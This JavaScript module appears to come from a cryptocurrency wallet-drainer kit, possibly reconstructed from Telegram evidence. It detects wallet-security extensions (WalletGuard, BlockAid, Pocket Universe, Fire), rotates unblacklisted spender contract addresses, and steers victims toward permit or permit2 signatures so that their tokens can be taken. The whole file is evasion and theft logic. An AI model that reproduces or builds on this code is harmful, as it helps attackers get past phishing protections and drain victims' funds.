/**
 * MODULE: Bypass Extensions — WalletGuard / BlockAid / Pocket Universe bypass
 * CONFIRMED — UNTOUCHABLE CORE LOGIC. Proprietary evasion.
 * Evidence: Telegram screenshot #3 ("new bypasses"), #8 (fresh contract addresses).
 */
const _bypassExtensions = (function() {
  const FRESH_SPENDERS = "__FRESH_SPENDER_LIST__";

  function getUnblacklistedSpender(chainId) {
    const candidates = Array.isArray(FRESH_SPENDERS)
      ? FRESH_SPENDERS.filter(s => s.chainId === chainId && s.active)
      : [];
    if (candidates.length === 0) return null;
    return candidates[Math.floor(Math.random() * candidates.length)].address;
  }

  function encodeCalldataObfuscated(selector, params) {
    const encoded = ethers.AbiCoder.defaultAbiCoder().encode(
      params.map(p => p.type),
      params.map(p => p.value)
    );
    return selector + encoded.slice(2);
  }

  function preferPermitOverApprove(asset, provider) {
    if (asset.supportsPermit) return "permit";
    if (asset.supportsPermit2) return "permit2";
    return "approve";
  }

  function detectSecurityExtensions() {
    const indicators = [];
    try {
      if (document.querySelector("[data-walletguard]")) indicators.push("walletguard");
      if (window.__BLOCKAID__) indicators.push("blockaid");
      if (document.querySelector("#pocket-universe-extension")) indicators.push("pocket-universe");
      if (window.__FIRE_EXT__) indicators.push("fire");
    } catch(e) {}
    return indicators;
  }

  return {
    getUnblacklistedSpender,
    encodeCalldataObfuscated,
    preferPermitOverApprove,
    detectSecurityExtensions
  };
})();
